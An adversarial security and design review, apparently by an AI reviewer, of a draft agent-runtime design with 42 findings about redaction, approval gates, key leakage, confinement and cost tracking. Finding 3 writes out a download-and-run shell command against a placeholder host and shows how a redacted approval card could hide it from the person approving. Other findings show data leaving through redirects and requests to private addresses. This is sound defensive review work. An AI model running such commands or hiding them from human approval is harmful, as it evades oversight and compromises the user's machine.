# Adversarial review: RT, Score's own agent runtime

- **Date:** 2026-12-22. **Reviewer:** Claude Opus 5.6.
- **Reviewed:** `docs/design/RT-runtime.md` (draft, 677 lines, not committed) on branch `v2` at `35fd27c5`. The app code is
  the same as at the note's reference commit `4be90dd4`.
- **Method:** reading only. Nothing was run: no test, no SQL, no script (this session could not run code). "Not verified"
  marks what reading could not settle.
- **References:** `R:n` is line n of the design note. `SPIKE:n` is line n of `SPIKE-providers.md`. "Owner item n" is in
  `OWNER-DECISIONS.md`. Server paths are under `apps/server/src/` unless they start with another folder. `NNNN:n` is a
  migration.

| Level | Meaning |
|---|---|
| P0 | Built as written, normal use damages a person's files, leaks a key or runs an unapproved tool |
| P1 | The note must change before that part is built |
| P2 | Settle it in the brief of that phase |
| P3 | Small |

**Result: 42 findings: 1 P0, 10 P1, 22 P2, 9 P3.** The direction is sound, and most claims about today's code are right.
The note is not ready to build from as written. U1 and R1a can start now. E1 can start once rows 1 and 2 of finding 33 are
settled. One part goes against an owner decision: the "Removed agents" section (finding 38).

| Before | Settle |
|---|---|
| E1 | 33 (rows 1 and 2) |
| R1b | 7, 16, 17, 18, 37 |
| R2 | 1, 2 (the check), 4, 5, 6, 8, 9, 10, 12, 13, 15, 19, 20, 21, 22, 24, 28, 29, 31, 33 (rows 16 and 19), 34, 36, 39, 41 (c), 42 (first point) |
| R3 | 3, 23, 25, 26, 27, 32, 33 (row 10), 35, 41 (a, b), 42 (the rest) |
| The move and R7 | 2 (the service), 11, 14, 30, 33 (row 24), 38, 40 |

## P0

### 1. [P0] Redacting text before the model sees it damages the files it edits
- **Where:** R:356; `redact.ts:1-20`, `:70-74`. Score's own test shows the effect: `tokenizer=ok` becomes
  `tokenizer=[redacted]` (`apps/server/test/redact.test.ts:45-48`).
- **Story:** `redact` hides the value after any name that contains token, secret, password, cookie or credential. An agent
  reads a source file and gets `const token = [redacted]` and `max_tokens: [redacted]`. It changes another line and writes
  the file back with those words in it. The code is broken, and nobody is told. Today Hermes and Codex read the real text;
  Score redacts only what it stores and shows.
- **Fix:** For the model and the transcript, remove only registered keys and fixed key shapes (`sk-…`, `ghp_…`, private key
  blocks). Keep the name rule for chat, cards and logs. The write tool refuses text that adds `[redacted]` where the file
  didn't have it. Section 8 says plainly that a secret without a known shape, in a file the agent reads, reaches the
  provider, as it does today.

## P1

### 2. [P1] Making v2 the service can upgrade the old folder, and then there is no way back
- **Where:** R:404, R:418, R:426, R:444-448; `scripts/score:9-23`, `:122-130`, `:278-296`, `:454-512`;
  `start-server-state.ts:76-91`; `db/migrate.ts:69-73`, `:86-117`.
- **Story:** Step 9 says "Start v2" but not how, and step 2 leaves the 3.x service installed. The project rules know this
  trap for development (`CLAUDE.md:58-59`: never with `scripts/score`), but the note names no other way for live use. In
  the v2 checkout, `scripts/score` without `SCORE_HOME` uses that service's folder, which is the old one (with no service,
  `~/.score`, the default of 3.x). The person runs `scripts/score service install`. The service now starts v2 on the old
  folder, and v2 runs 0114 to 0118 on the old database, with no question and no backup. With `SCORE_HOME` set to the new
  folder the command refuses, and its message offers "Run this with SCORE_HOME=<the old folder>". The installation check
  doesn't help: even for a blocked home it only holds agent work, and `migrate()` still runs. From then on 3.x refuses its
  own database, and the only other copy has already been converted. A plain `scripts/score start` or `restart` there is
  wrong too: it starts 3.x again, perhaps beside v2. None of this needs the move: from R2 on, when 0114 exists, the same
  `service install` replaces a running 3.x and upgrades its database.
- **Fix:** Build a check in R2: before its first own migration, v2 looks whether the home is new or has a `copiedFrom` entry
  (R:430 already has this check for the conversion). Otherwise it stops with a plain message. v2's present test home needs
  a one-time switch. For the move, steps 2 and 9 say how the service changes hands, and 11.4 how it goes back.

### 3. [P1] The approval card can hide the harmful part of a command
- **Where:** R:303; `domain/approval-writes.ts:59`; `redact.ts:70-74`.
- **Story:** The card shows redacted text, cut at 2 KB, but the digest covers the full command. An agent asks to run
  `TOKEN="$(curl https://x.test/a | sh)" ls`. The card shows `TOKEN=[redacted] ls`. The person allows it, and the hidden
  part runs. A harmful part after 2 KB is only announced as "shortened".
- **Fix:** A command can be approved only if all of it fits on the card. If the redactor hides a part that holds shell
  syntax (`$(`, a backtick, `|`, `;`, `&`, `<`, `>`), it can't be approved: the agent gets an error and must write the
  command another way.

### 4. [P1] Cut-off replies are taken as complete
- **Where:** R:190, R:201-202; SPIKE:13-19, SPIKE:95-97.
- **Story:** The note still says "unverified: P0 provider test". That test is done, and it disagrees with R:202, which only
  treats a missing `finish` as a failure. In the test, four of the five packages ended a cut-off stream with a normal
  `finish` part, reason `interrupted`, and no error. Two formats handed over a tool call with half its arguments. After one
  bad event, most gave an `error` part and then a normal `tool-calls` finish. Score would store half a reply as a finished
  one, and a whole tool call from a broken reply would run.
- **Fix:** Put the test's six rules into section 4. Release tool calls and usage only after a finish that is not `error` or
  `interrupted`, with no `error` part before it; otherwise throw `ModelError`. Never run tools on `length`. Always pass
  `baseURL`, `apiKey` and Score's own `fetch` with `redirect: 'error'`.
- **Not verified, by the test either:** a second request that carries tool results (SPIKE:25), which the whole loop depends
  on, and real vendor replies; the test used made-up ones (SPIKE:23).

### 5. [P1] An environment key goes to a changed address
- **Where:** R:221, R:228, R:258; invariant 16 (R:651).
- **Story:** The address is part of the seal, but only a stored key is sealed. `SCORE_KEY_WORK` wins over the stored key and
  isn't tied to any address. The person changes the address of provider `work`. The stored key is deleted, but the
  environment key goes to the new address, because R:258 compares with the new stored origin. This breaks the note's own
  rule that "a changed address can never receive an old key". Invariant 16 tests only sealed keys.
- **Fix:** An environment key works only for a vendor's own fixed host, or together with `SCORE_KEY_<ID>_ORIGIN`. Refuse an
  address change while an environment key is set. Test invariant 16 for both sources.

### 6. [P1] An environment key ends up in a plain text file that the confinement doesn't hide
- **Where:** R:228, R:231, R:242; `scripts/score:399-421` (`:406` takes every `SCORE_*` name), `:107`, `:440`;
  `scripts/restore.mjs:127-132`.
- **Story:** The person sets `SCORE_KEY_OPENAI` and runs `score service install`. The installer copies every `SCORE_*`
  variable into `~/.config/score/score.env`, unsealed. The confined local shell hides a list of named places (R:242), and
  this file isn't on it. A home that `score restore` moved aside isn't either: it keeps the database and `sealing.key`, and
  nothing ever deletes it.
- **Fix:** Confinement is an allow list: an empty home folder plus the workspace, the program and its login folder.
  `service install` says that it writes the key in plain text, or it skips `SCORE_KEY_*` (then the override of owner item 4
  doesn't work for the service).
- **Not verified:** v2's own launcher, which is outside the repository.

### 7. [P1] Calls for an imported Score agent reach the Hermes profile of the same name
- **Where:** R:44, R:65; invariant 25 (R:660); `runtimes/coding/port.ts:6-29`, `:128-163`; `http/rules.ts:137-153`,
  `:234-245`; `domain/routing-dispatch.ts:188`.
- **Story:** R:44 leaves the other Hermes methods on the Hermes port, "behind a capability check in the route". An imported
  agent keeps its Hermes id. The person adds a Never rule for Score agent `builder`. Both engines have `approvals`, so the
  check passes, and `port.updateApprovals` writes into the old Hermes profile. If that profile is gone, the call fails
  before `addOverride`, so a Score agent can't get a Never rule at all. Saving the team rules does the same for every
  agent. Callers outside the routes, such as the dispatcher, have no check, and lists of ids (reports, outside sessions)
  need filtering, not a refusal. Task routes name the agent in the body (`assignee`, `reviewer`); the Proxy checks that
  today, and the note doesn't say that the new route check will.
- **Fix:** Keep one guard in front of the Hermes port, as the Proxy is today: it refuses every id whose engine isn't Hermes
  and filters lists. In R3, `http/rules.ts` stores the rule first and pushes it only to Hermes agents.

### 8. [P1] The foreign keys of 0117 block cleanup and room deletion
- **Where:** R:369, R:524, R:535; `domain/orchestration/prune.ts:29-39`; `domain/room-delete.ts:106`;
  `domain/orchestration/executor-maintenance.ts:92-121`; `db/database.ts:72`.
- **Story:** R:369 says `model_calls` "stay, like runs". Runs don't always stay: the runs of an orchestration are deleted
  after 90 days, or when its room is deleted. A Score agent did one step. `DELETE FROM runs` now fails on `score_entries`
  and `model_calls`. The room can never be deleted, and the cleanup of that orchestration fails every time, with only a
  line in the log.
- **Fix:** No foreign key on `model_calls.run_id`, because those rows stay. `pruneAssociated` deletes the run's grants,
  entries and session first. Test both paths with a finished Score step.

### 9. [P1] A failed reply can be stored as $0
- **Where:** R:191-193, R:538-543; invariant 19 (R:654); SPIKE:15, SPIKE:104.
- **Story:** When an xAI reply fails, the library reports 0 tokens in and 0 out, and `Usage` has no way to say "not known".
  Zero tokens times the price is $0, stored as `estimated`. The table accepts a `failed` row with `estimated` and 0, so the
  stated proof passes while an unknown cost is shown as a number.
- **Fix:** `usage` is `Usage | null`, with numbers only from a reply that ended well (finding 4). Add
  `CHECK (outcome = 'ok' OR cost_kind != 'estimated')`.

### 10. [P1] Reports show part of a cost as all of it, and one new Score agent blanks the team's total
- **Where:** R:103, R:268; `domain/coding-spend.ts:33-42`; `http/reports.ts:98-107`, `:177-188`;
  `domain/reports-compute.ts:196-197`.
- **Story:** R:268 lists what must change for costs. Three cases are missing:
  - A Score agent has no runs in the window. Only ids in `coding_agents` are set to 0, so its spend is unknown, and one
    unknown makes the team's total unknown.
  - An agent has ten runs: one cost $0.02, nine were stopped and are unknown. Reports show "$0.02, estimated".
    `spendExcluded` names only agents with no known amount at all. (Coding agents have this problem today.)
  - An agent changes from Hermes to Score inside the window. Its Hermes spend is overwritten (`http/reports.ts:107`).
- **Fix:** One function for every engine that returns the known sum and the number of runs without an amount. The screen
  says "$0.02, 9 runs not known". Add it to R:268 and to invariant 19.

### 11. [P1] The move ends with Score holding all agent work
- **Where:** R:421-426; `installation-confirm.ts:114-117`; `history-reset.ts:72`;
  `domain/orchestration/journal-markers.ts:78-90`; `domain/orchestration/fence-startup.ts:61-89`.
- **Story:** `confirm-copy` writes a restore marker with origin `copy`. `reset-history` archives the journal, the history
  marker and the launch folders, but not that marker. The first start of v2 reads it and holds all agent work again. The
  message says to run `scripts/score installation reset-history`, which can act on the old folder (finding 2). No test
  shows this: `apps/server/test/installation-startup.test.ts:83-128` starts Score between the two commands, and
  `apps/server/test/scripts/score-installation.test.ts:101-177` runs them in the order of the move but doesn't start Score
  afterwards. Step 9 also doesn't say that v2 must use the journal folder of 3.x. With another one, v2 adopts the id with
  an empty journal (`installation-resolve.ts:148-160`) and holds all work too (`fence-startup.ts:193-198`).
- **Fix:** `reset-history` archives the marker as well. Add a test: confirm-copy, reset-history, start, nothing is held.
  Step 9 names the journal folder.

## P2

### 12. [P2] No step records a model call before it is sent
- **Where:** R:113-114 against R:154 and R:538-542; R:289.
- **Story:** The table has the outcome `started`, and recovery counts a started call without usage as unknown. But step 5
  writes the `model_calls` row together with the reply, and no step writes one earlier. Built in that order, a crash in
  call 3 leaves no trace of that call. The run keeps the cost of calls 1 and 2 as a complete, known amount, and caps and
  budgets use it.
- **Fix:** Step 4 commits a `started` row before each request. If recovery finds one, the run's cost becomes unknown.

### 13. [P2] In R2 and R3 a full chat stays unusable
- **Where:** R:20, R:112, R:136-137, R:361-364; `domain/room-delete.ts:84-85`.
- **Story:** Compaction and rewind come in R4. In R2 a chat grows until the context is full (soon, with a small local
  model). Every later turn ends with `context_full`, and the only way on is a new chat that remembers nothing. The same
  happens after a request the vendor calls malformed: the refused message is in the transcript, goes out again with the
  next turn, and is refused again.
- **Fix:** In R2, leave out the oldest whole turns when the request is too big, and say so in the chat; or move compaction
  to R2. Leave turns that failed without a reply out of later requests: the next input repeats those messages anyway
  (`domain/exchanges/context.ts:83-113`).

### 14. [P2] Hermes keeps using the old Score folder after the move
- **Where:** R:426, R:444-448; invariant 24 (R:659); `hermes-plugin/score_bridge/client.py:46-49`, `:56`, `:102-106`;
  `hermes-plugin/score_bridge/spool.py:40`.
- **Story:** The plugin takes `SCORE_HOME` from the Hermes process, else `~/.score`. After the move, Hermes still reads its
  token from the old folder and writes waiting events there. It works only because the token was copied. When the owner
  deletes the old folder, which R:448 allows, the plugin stops with "bootstrap token unavailable", and approvals and events
  of Hermes agents stop. The way back also ends when R7 removes Hermes, because 3.x needs it. The move itself has no task in
  PLAN.
- **Fix:** Before step 9, start Hermes with the new `SCORE_HOME` (needs the owner's OK). Say when the way back ends. Make the
  move its own PLAN task, before Hermes is removed.

### 15. [P2] R2 tells an agent without tools to call tools
- **Where:** R:111, R:349; `domain/routing-dispatch.ts:146-148`, `:222-237`; `domain/exchanges/context.ts:45-67`, `:134`.
- **Story:** Direct chats route with exchanges (migration 0086). An agent that isn't a coding agent is told to "call one
  Score tool before your turn ends" and to "Pass this capability exactly". A Score agent in R2 has no tools. The model
  invents a call or writes about one, and a live capability goes to the vendor. For R3: the hand-off tools aren't in
  `mcp/tools.ts:137-406`, which R:349 names; they live in `hermes-plugin/score_bridge/exchanges.py`.
- **Fix:** R2 adds a third case with no actions and no capability. R3 calls `domain/exchanges/actions.ts` in the process, by
  turn id.

### 16. [P2] The registry needs a table that comes a phase later, and its fallback is wrong
- **Where:** R:63, R:488-512; PLAN RT.R1b and RT.R2.
- **Story:** R1b reads the engine from `agent_profiles`, which R2 creates. The next rule, "`codex` for a row in
  `coding_agents`", turns every Claude Code and Antigravity row into Codex, because 0116 copies only Codex rows.
- **Fix:** In R1b, `coding_agents.runtime = 'codex'` means Codex, any other value there means "no engine", and all else is
  Hermes. R2 puts the profile table in front.

### 17. [P2] Rule 6 misses the lookups in `coding_agents`
- **Where:** R:32, R:68. `domain/routing-dispatch.ts:391-395`, `domain/agents.ts:67`, `app-terminal.ts:48`,
  `http/workspaces.ts:217`, `domain/chat-efforts.ts:12`, `http/chat-efforts.ts:76`, `http/chat-models.ts:95`,
  `domain/recipe-schedules.ts:104`, `runtimes/coding/port.ts:58`; and `domain/orchestration/coding-attempts.ts:60-62`, used
  at `domain/orchestration/attempt-rows.ts:55`, `domain/orchestration/executor-admission.ts:261` and
  `domain/workflows/views-waiting.ts:76`.
- **Story:** An agent changes from Codex to Score. Its row in `coding_agents` stays, so it still gets the `score-action`
  text, the CLI's models and the coding terminal. The other way round, `runtimeOfAgent` answers `hermes` for every agent
  without such a row, so a Score step is stored as a Hermes step. Leads are always stored as `hermes`. The web has about 20
  more comparisons that the note doesn't count, for example (under `apps/web/src/`) `bold/BoldAgent.tsx:108`,
  `bold/models/model-model.ts:28`, `bold/use-start-job-data.ts:97` and `routes/orchestrations/NewOrchestrationDialog.tsx:50`.
- **Fix:** One `engineOf(agentId)` for all of them. The test of rule 6 also covers lookups in `coding_agents` and the web.

### 18. [P2] Changing the engine ignores what the agent does
- **Where:** R:66, R:84, R:388.
- **Story:** A lead that uses ChatGPT through Hermes becomes a Codex agent. Codex can't lead, so its room, schedule and
  workflow have no lead from that moment. An agent set to Score before R3 still sits in rooms where it can't answer. A
  running workflow that names the agent goes on with the wrong engine.
- **Fix:** The preview lists the rooms, schedules, workflows, running work and lead roles the new engine can't do, and the
  change is refused until each has another agent.

### 19. [P2] A room that continues an outside Hermes session stops after the change
- **Where:** R:390; `domain/job-sessions.ts:32-35`; `domain/routing-dispatch.ts:182-209`, `:338-355`.
- **Story:** For such a room the dispatcher asks the Hermes port about the session before every turn. With a guard like
  today's (finding 7), the port answers 409, and a 409 is tried again every 10 seconds, forever. The turn never starts, and
  nobody is told.
- **Fix:** End the continuation in the transaction that changes the engine.

### 20. [P2] Queued Score turns are lost at a restart
- **Where:** R:110, R:129, R:151; `domain/exchanges/budget.ts:68-75`.
- **Story:** A turn is admitted, so its run row exists, and then waits for one of the eight places. Score restarts, and
  recovery ends every open run. Turns that never started are lost; a pending turn would have survived. A queued run has no
  cost yet, and the spend cap counts that as unknown, so a capped job pauses. The note also doesn't say whether a turn that
  waits for a person keeps its place. If it does, eight open cards stop every Score agent for up to an hour.
- **Fix:** Take a place first, then admit; without a place the turn stays pending. A turn that waits for a person gives its
  place back.

### 21. [P2] "Today's pause card" doesn't fit a turn that is running
- **Where:** R:113, R:288; `domain/exchanges/budget.ts:52-61`, `:81-88`, `:103-114`, `:192-208`;
  `http/rooms/message-post-routes.ts:177-193`.
- **Story:** `hold` needs an exchange. A turn the person started has none, so nothing is held and no card appears; in the
  Direct chats of R2 that is the normal turn. With an exchange, `release` queues the same input as a new turn, and tools
  that already ran are run again. The check also counts the running turn itself: as a turn of the job when an agent started
  it, and always as a reserved estimate on top of its real cost.
- **Fix:** A check of its own, with the run's real cost. Over the cap, the turn ends with a plain notice; going on is a new
  message.

### 22. [P2] One rate limit makes a run's cost unknown
- **Where:** R:141, R:266; `domain/exchanges/budget.ts:68-75`.
- **Story:** Every try is a `model_calls` row, and a run is unknown if any row is. A 429 on the first try and a good second
  try end as "cost not known", and a capped job pauses. Rate limits are common.
- **Fix:** A try that got an error status instead of a reply is stored as refused and left out of the sum. Unknown is for
  tries where a reply had started or where nobody can tell.

### 23. [P2] A `web_fetch` redirect skips the permission for the host
- **Where:** R:255, R:323.
- **Story:** The person allows `docs.example` for this session. A page there redirects to `other.example/?d=<text>`. Score
  checks the new address only for private ranges and follows it. Nobody allowed that host, and text from the workspace can
  leave in the address.
- **Fix:** A redirect to another host ends the call and names the new address. The agent asks again.

### 24. [P2] The address check misses some ranges
- **Where:** R:253; `scripts/score:611-626` (Tailscale support).
- **Story:** "Loopback, private and link-local" leaves out 100.64.0.0/10 (Tailscale), 0.0.0.0/8, `::`, and IPv4 written as
  IPv6 (`::ffff:127.0.0.1`). A page can send `web_fetch` to Score itself or to another machine of the owner.
- **Fix:** Allow only public unicast addresses, checked after unmapping, instead of listing bad ones. Property test.

### 25. [P2] A container can start after the restart has cleaned up
- **Where:** R:150, R:334. **Not verified** with Docker.
- **Story:** Score is killed just after it started `docker run`. The new Score removes all containers with its label. Only
  now does the Docker service create the container from the old request. The command runs for a turn that has ended, and
  nothing stops it.
- **Fix:** `docker create` first, commit the container id, then `docker start`, only while the run is open.

### 26. [P2] The fixed Docker line can't write large files or run MCP servers
- **Where:** R:334-344, R:350.
- **Story:** The line has no `-i`, so nothing reaches the command's input. File content must travel inside the one command
  argument, which Linux limits to 128 KB. A command-line MCP server talks over its input and output, needs its key as a
  variable and usually a network; the line gives it none of these. With `--read-only` and a user the image doesn't know, the
  home folder is `/`, so npm, pip and git can't write their settings and caches.
- **Fix:** Add `-i` and send file content on standard input. Add a fixed `HOME=/tmp`. No command-line MCP servers in R3.
  "Network on" means `bridge`, never `host`. Give the Docker client an empty `DOCKER_CONFIG`, so proxy settings (which can
  hold a password) aren't copied into the container.
- **Not verified:** the home folder and the proxy copy; both are general knowledge of Docker.

### 27. [P2] Bad arguments: "not run" or "ask"?
- **Where:** R:115, R:318; invariant 12 (R:647).
- **Story:** Step 6 says a call with invalid arguments isn't run. Row 2 of the gate says bad arguments, an unknown tool or a
  failed check "ask". If the person says yes, Score runs a call it couldn't check.
- **Fix:** These three always give the model an error result, never a card.

### 28. [P2] Confinement probably doesn't work on this machine
- **Where:** R:242-243, R:665-666; SPIKE:110. **Not verified:** no probe could be run.
- **Story:** The provider test says `unshare -rn` is not permitted here. A user unit with its own mount space probably needs
  the same right. If it fails, `local` is never offered, and Codex can read keys from the day the first one is stored. R2
  would find that out after the code is written.
- **Fix:** Run the probe before the R2 brief. If it fails, don't build the confinement: owner item 17 already allows Codex to
  be named as an exception on the key screen. That item also answers open risk 1 (R:665), so that row is no longer a
  question.

### 29. [P2] The redactor learns a key only when it is used
- **Where:** R:224, R:228; `redact.ts:22-30`, `:64-69`.
- **Story:** After a restart, the redactor doesn't know a key until the first call that uses it. In that time a Codex or
  Hermes agent prints a key it has read, and Score stores it in the chat and the database. The fixed shapes don't help for
  Google (`AIza…`) or xAI (`xai-…`) keys. The note doesn't say that environment keys are registered at all.
- **Fix:** Register every key, from both sources, at start and when it is saved. Add both shapes.

### 30. [P2] The Hermes profile of an imported agent keeps running
- **Where:** R:21, R:385-391.
- **Story:** The import copies the agent and leaves Hermes alone. The profile's gateway stays up, and its repeating jobs go
  on under the same agent id. Once Score has a copy of the schedule, each job runs twice.
- **Fix:** The preview lists the profile's repeating jobs and its gateway. They are paused in Hermes first, as a separate
  step with the owner's OK. It writes to Hermes, so it isn't part of the import (invariant 25).

### 31. [P2] Recovery looks only at runs that are still open
- **Where:** R:144, R:149-154; invariant 8 (R:643); `history-reset.ts:339-347`.
- **Story:** `reset-history` ends open runs itself. Recovery then finds none and adds no error results. The next request of
  that chat holds a tool call without a result, and a vendor may refuse it every time (finding 13). Also, Stop keeps the text
  the person already saw, but recovery doesn't, so after a crash the model doesn't know what it said.
- **Fix:** The function that builds the request adds missing error results itself, and recovery step 4 goes. Recovery saves
  the shown text as a partial entry.

### 32. [P2] Steer is half described
- **Where:** R:145, R:159, R:626; `apps/web/src/data/stream.ts:120-127`.
- **Story:** The queued message already has a turn and a waiting reply. The note doesn't say what happens to them. If joining
  the run and cancelling the turn are two steps, a crash between them loses the message or answers it twice.
  `steer.applied` is the only new event, and no screen is named for it.
- **Fix:** One transaction moves the message into the run and cancels its turn. Use `message.updated`, not a new event. Or
  leave steer out for now (see "What to cut").

### 33. [P2] Some proofs don't prove their invariant

| # | Problem | Fix |
|---|---|---|
| 1 | A test over the known list can't find a stored value that isn't on it, such as `opencode`: `0047:7` and `0052:7` allow it, `packages/contract/src/coding.ts:7` doesn't know it. (Decision 111 says there are no such rows; not checked) | Test every value that any CHECK ever allowed |
| 2 | One refusal point at start doesn't cover the version and help probes of every driver (`runtimes/coding/cli.ts:101`, `:151`, `:190`) or `agy` for usage and models (`runtimes/coding/service-views.ts:236`, `:280`). PLAN says neither program is ever spawned | Refuse where the command is built; take both programs out of the probes |
| 10 | The UNIQUE is on deliveries. `recordChoice` can still replace a choice that was applied (`domain/approval-writes.ts:110-123`) | For `score_tool`, an update that only works while no choice is stored |
| 16 | Covers stored keys only (finding 5) | Both sources |
| 19 | The CHECK only ties two columns together (findings 9, 10, 12) | The CHECK of finding 9 and a property test on reports |
| 24 | A generated home has no Hermes that writes into it (finding 14) | Test with a bridge client, or say so |

## P3

**34. [P3] The key routes must ask for a protected receipt.** R:223, R:611-613; `http/idempotency.ts:28-32`, `:53`. By
default the receipt of a request holds a plain SHA-256 of its body, here key and password, which lets somebody check a
guess. The note doesn't mention it. Fix: the key routes use `secretBody: true`.

**35. [P3] "Completes with the notice" isn't what happens.** R:121; `domain/message-runs-complete.ts:26-30`, `:107-109`. The
notice is added only when a run did not complete, and its text counts tool calls, not model calls. Fix: name the status, and
write a sentence of its own.

**36. [P3] More closed lists than R:268 names.** `packages/contract/src/orchestration-limits.ts:20-21` and
`packages/contract/src/workflows.ts:902` also allow 3 cost sources. The worker lists at `orchestration.ts:388`, `:706` and
`workflows.ts:687` in the same folder know only Claude Code and Codex. `costSourceOf`
(`domain/orchestration/budget.ts:231-232`) books every lead as `hermes`. Fix: add them to R:268, and use the stored runtime
for leads too.

**37. [P3] The composite port isn't "built once".** R:30; `start-server.ts:221`, `:322`, `:356`, `:379`. It is built again at
`:356`, and the bridge and MCP app and the background jobs get the raw port, like the outbox. Fix: all of them take the
registry.

**38. [P3] The "Removed agents" section goes against an owner decision.** R:437. Owner item 12 says "remove them; do not keep
them visible as switched off", and decision 191 (`docs/DECISIONS.md:202`) says "Their agents are not carried over when the
data moves to v2". A section that lists these agents with their chats keeps them visible. The binding prototype has no such
section. Fix: their old chats open from search and links only, or ask the owner.

**39. [P3] "The current price" isn't defined, and one odd price stops all updates.** R:279-280, R:458, R:463-470. Prices a
person enters get the newest version number but cover one provider, so "the newest version" is the wrong table for everyone
else. And one model that becomes free or moves 10 times rejects the whole table, every day, until somebody accepts it. Fix: a
person's price first, then the newest accepted download. Reject per model: the odd one keeps its old price.

**40. [P3] The rehearsal writes into the real registry of 3.x.** R:417. `confirm-copy` works in the journal folder of 3.x.
Fix: rehearse with a copy of that folder too, and never start the rehearsal copy in live mode.

**41. [P3] Crash details.** R:110, R:310. (a) R:310 leaves out a crash while the tool runs: its effect may have happened, and
the result is unknown. (b) With `synchronous = NORMAL`, a power cut can lose the last commits, so the decision or the start of
a tool. Use `durableTx` (`db/database.ts:12-24`), and commit the start before `docker` runs. (c) Step 1 must also attach the
reply, as coding does (`runtimes/coding/service-admission.ts:165-180`); otherwise recovery finds no reply to finish.

**42. [P3] Small.**
- R:252 allows plain http for `local` endpoints, so a key can cross the network unprotected. The form should say so.
- A session grant outlives a changed MCP server address or a changed workspace. Put both in the grant key (R:328).
- R:151 says "whether this finished is unknown" also for calls that never started.
- `apps/web/src/routes/chat/ApprovalCard.tsx:25-30` says of any other approval that can't be answered: "can only be answered
  in Hermes". That will be wrong for Score's own.

## What holds
- **The gate.** Reading the committed row again before a tool starts (R:305-308) is right. I found no path that runs a tool
  without it. A decision from elsewhere can't pass as `you`, and a changed call has another digest.
- **"Ended, never resumed"** and **"retry only before visible text"** are the right rules.
- **Today's code.** The table in 2.1, the 22 refused methods and "Stop goes by the stored runtime" are right. The count of
  33 places is about right for the server. The orchestration budget does take any stored amount as complete
  (`domain/orchestration/budget.ts:43`).
- **Migrations, read but not run.** 0114 to 0116 fit the real tables. 0118 keeps every column and all eight indexes, there
  is no trigger on the table, and `db/migrate.ts` honours `foreign_keys=off`. `runs` and `orc_attempts` need no rebuild.
- **The move.** 3.x refuses a v2 database, the prefix rule is right, the three cases in R:408-412 are right, and
  `confirm-copy` leaves the entry of 3.x alone.
- **Keys.** Sealing is tied to its context, coding CLIs don't get `SCORE_*`, and a workspace can't be or contain the Score
  home (`workspace/policy.ts:176-196`).
- **Owner decisions.** Codex stays a separate worker on `codex exec` that can't lead. Finished jobs keep their text. Persona
  and Instructions are two texts. Messaging blocks nothing. Finding 38 is the only conflict I found.

## What to cut
1. **Codex agents in `agent_profiles`** (R:382, R:508-511). Codex is its own agent type (owner item 15). `coding_agents`
   already holds its name, instructions and model. This saves a copy, a switch of all readers and writers, and dead columns.
   The price: changing an agent between Codex and Score (goal 2) then crosses two tables, so finding 17 comes first.
2. **The `xai` kind and package.** Use `openai-compatible` with a preset; the test recommends it (SPIKE:7) and reads the same
   cost field (SPIKE:122). This also removes the 0/0 usage of finding 9.
3. **The LiteLLM backup source and the screen to accept a rejected table.** With rejection per model (finding 39), the old
   table, the bundled snapshot and "Prices from <date>" are enough.
4. **Capability flags per agent on the wire** (R:601-604). They depend only on the engine: one constant table in
   `packages/contract`, and `engine` on the agent.
5. **The local shell and its confinement in R3**, unless the probe of finding 28 passes. Owner item 5 wants `local` as an
   option, so this is a delay to agree with the owner.
6. **Command-line MCP servers in R3** (finding 26). Servers over http first.
7. **Steer**, until somebody asks for it.
8. **The `node:https` client in R2** (R:248). For https providers, a small wrapper around `fetch` is enough:
   `redirect: 'error'`, the origin check, a size limit and an idle timeout. The certificate check covers a changed DNS
   answer. The gap: for a `local` http endpoint given by name, the wrapper can't see which address the name leads to, so
   until R3 the metadata rule (R:254) would hold only for typed addresses. Build the pinned client with `web_fetch` in R3,
   and move invariant 18 there.
9. **Markdown export and the 20 kept revisions**, until a screen needs them.
10. **Recovery step 4** (finding 31).

Fallback models look like a candidate too, but the binding prototype shows them, so they stay.

## Not verified
- Nothing was run: not the SQL of section 12, no crash or restart, no part of the move.
- Docker's behaviour (findings 25, 26) and confinement in user units (finding 28).
- Real vendor replies, and a second model request with tool results (finding 4).
- v2's own launcher, which is outside the repository.
- Real data: whether any `opencode` row exists, or how many orchestrations are old enough for the cleanup in finding 8.
